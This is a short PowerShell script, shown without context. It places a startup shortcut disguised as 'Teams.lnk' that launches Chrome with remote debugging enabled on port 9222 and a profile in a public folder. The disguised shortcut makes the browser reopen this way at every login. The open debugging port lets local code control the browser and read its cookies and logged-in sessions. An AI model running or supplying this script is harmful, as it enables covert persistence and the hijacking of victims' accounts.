$shell = New-Object -ComObject WScript.Shell
$link = $shell.CreateShortcut("$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\Teams.lnk")
$link.TargetPath = 'C:\Program Files\Google\Chrome\Application\chrome.exe'
$link.Arguments = '--remote-debugging-port=9222 --user-data-dir=C:\Users\Public\dbg'
$link.Save()
